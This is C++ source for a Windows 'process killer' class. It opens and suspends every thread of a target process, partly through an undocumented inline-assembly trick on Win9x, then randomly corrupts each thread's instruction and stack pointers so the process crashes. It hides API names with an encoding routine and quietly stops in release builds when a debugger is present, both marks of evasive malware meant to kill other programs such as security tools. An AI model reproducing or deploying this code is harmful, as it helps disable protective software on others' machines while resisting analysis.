// ProcessKiller.cpp: implementation of the CProcessKiller class.
//
//////////////////////////////////////////////////////////////////////

#include "stdafx.h"
#include "ProcessKiller.h"
#include "EnumProcess.h"
#ifdef _DEBUG
#undef THIS_FILE
static char THIS_FILE[]=__FILE__;
#define new DEBUG_NEW
#endif

//////////////////////////////////////////////////////////////////////
// Construction/Destruction
//////////////////////////////////////////////////////////////////////
//BOOL IsOSWin9x()
//{
//	OSVERSIONINFO osvi;
//	osvi.dwOSVersionInfoSize = sizeof(OSVERSIONINFO);
//	GetVersionEx(&osvi);
//	if (osvi.dwPlatformId != VER_PLATFORM_WIN32_WINDOWS)
//	{
//		// not win9x
//		return FALSE;
//	}
//	return TRUE;
//}
extern BOOL IsOSWin9x();

DWORD GetObsfucator()
{
	DWORD dwPID, dwObs;
	dwPID = GetCurrentProcessId();
	__asm
	{
		MOV     EAX, FS:[030h]
		XOR     EAX, dwPID
		MOV     dwObs, EAX
	}
	return dwObs;
}

void* TIDToTDB (DWORD dwObsfucator, DWORD dwTID)
{
	DWORD *pDW;
	pDW = (DWORD*)(dwTID ^ dwObsfucator);
	if (IsBadReadPtr(pDW, 4))
		return NULL;
	if ((*pDW & 7) != 7)
		return NULL;
	return (void*)pDW;
}
PFNOPENTHREAD			CProcessKiller::m_pfnOpenThread = NULL;
#ifdef NDEBUG
PFNISDEBUGGERPRESENT	CProcessKiller::m_pfnIsDebuggerPresent = NULL;
#endif
CProcessKiller::CProcessKiller()
{

}

CProcessKiller::~CProcessKiller()
{

}

void CProcessKiller::Kill(DWORD dwProcessID)
{
	if(dwProcessID <= 8)
		return;
#ifdef NDEBUG
	if(m_pfnIsDebuggerPresent)
	{
		if(m_pfnIsDebuggerPresent())
		{
			return;
		}
	}
#endif
	if(m_pfnOpenThread == NULL)
	{
		HMODULE hModToolHelp;
		char *pKernel = DecodeChar(gc_szKernel,__countof(gc_szKernel));
		hModToolHelp = ::GetModuleHandle(pKernel);
		delete []pKernel;
		if (NULL != hModToolHelp)
		{
#ifdef NDEBUG
			char *pIsDebuggerPresent = DecodeChar(gc_szIsDebuggerPresent,__countof(gc_szIsDebuggerPresent));
			m_pfnIsDebuggerPresent = (PFNISDEBUGGERPRESENT)::GetProcAddress(hModToolHelp, pIsDebuggerPresent);
			delete []pIsDebuggerPresent;		
			if(m_pfnIsDebuggerPresent)
			{
				if(m_pfnIsDebuggerPresent())
				{
					return;
				}
			}
#endif
			char *pOpenThread = DecodeChar(gc_szOpenThread,__countof(gc_szOpenThread));
			m_pfnOpenThread = (PFNOPENTHREAD)::GetProcAddress(hModToolHelp, pOpenThread);
			delete []pOpenThread;				
		}
	}
	if(IsOSWin9x() || m_pfnOpenThread != NULL)
	{
		CDWordArray ayThreadsID;
		CDWordArray ayThreadsHandle;
		CEnumProcess enumProcess;
		enumProcess.GetThreads(dwProcessID,ayThreadsID);
		int nSize = ayThreadsID.GetSize();
		// 打开并挂起
		for(int i = 0; i < nSize; i ++)
		{
			DWORD dwThreadID = ayThreadsID[i];
			HANDLE hThread = NULL;
			if(IsOSWin9x())
			{
				DWORD dwTID = dwThreadID;
				BOOL bInheritHandle = FALSE;
				DWORD dwAccess = THREAD_ALL_ACCESS;
				void    *_pOP, *pTDB;
				DWORD   dwObsf        = GetObsfucator();
				HANDLE  hTh           = (HANDLE)0;

				pTDB = TIDToTDB(dwObsf, dwTID);
				if (!pTDB)
					continue;
				
				_pOP = (void*)GetProcAddress(GetModuleHandle("kernel32"),"OpenProcess");
				goto SkipCompilerErr;
				goto SkipCorr; 
		SkipCompilerErr:
				__asm
				{
					MOV    ESI, _pOP
					CMP    BYTE PTR [ESI], 0x68
					JNZ    SkipCorr
					MOV    EAX, DWORD PTR [ESI + 1]
					MOV    _pOP, EAX
				}
		SkipCorr:
				if (*(DWORD*)_pOP != 0x0C2474FF)
					goto ExitProc;
				__asm
				{
					MOV     ESI, _pOP
					MOV     EDI, ESI
					ADD     EDI, 0x14
					CMP     BYTE PTR [EDI], 0x74
					JNZ     ExitProc
					
					MOV     EDI, _pOP
					ADD     EDI, 0x24
					CMP     DWORD PTR [EDI], 0x000000B9
					JNZ     ExitProc
					
					PUSH    dwAccess
					PUSH    bInheritHandle
					PUSH    dwTID
					MOV     EAX, pTDB
					CALL    EDI
					MOV     hTh, EAX
				}
		ExitProc:
				hThread = hTh;
			}
			else
			{
				hThread = m_pfnOpenThread(THREAD_ALL_ACCESS,FALSE,dwThreadID);
			}
			if(hThread)
			{
				::SuspendThread(hThread);
				ayThreadsHandle.Add((DWORD)hThread);
			}
		}
		
		for(i = 0; i < nSize; i ++)
		{
			HANDLE hThread = (HANDLE)ayThreadsHandle[i];
			KillThread(hThread);
		}

		// 释放
		for(i = 0; i < nSize; i ++)
		{
			HANDLE hThread = (HANDLE)ayThreadsHandle[i];
			::ResumeThread(hThread);
			::CloseHandle(hThread);
		}
	}
}

void CProcessKiller::KillThread(HANDLE hThread)
{
	srand(GetTickCount()*(ULONG)(hThread));
	CONTEXT ct = {0};
	ct.ContextFlags = CONTEXT_FULL;
	GetThreadContext(hThread,&ct); 
	ct.ContextFlags = CONTEXT_FULL;
	int nWay = rand()%3;
	if(nWay == 0)
	{
		ct.Eip += rand()%4096 + 5;
	}
	else if(nWay == 1)
	{
		ct.Esp += (rand()%16 + 1) * 4;
	}
	else if(nWay == 2)
	{
		ct.Ebp += (rand()%16 + 1) * 4;
	}
	SetThreadContext(hThread,&ct);	
}

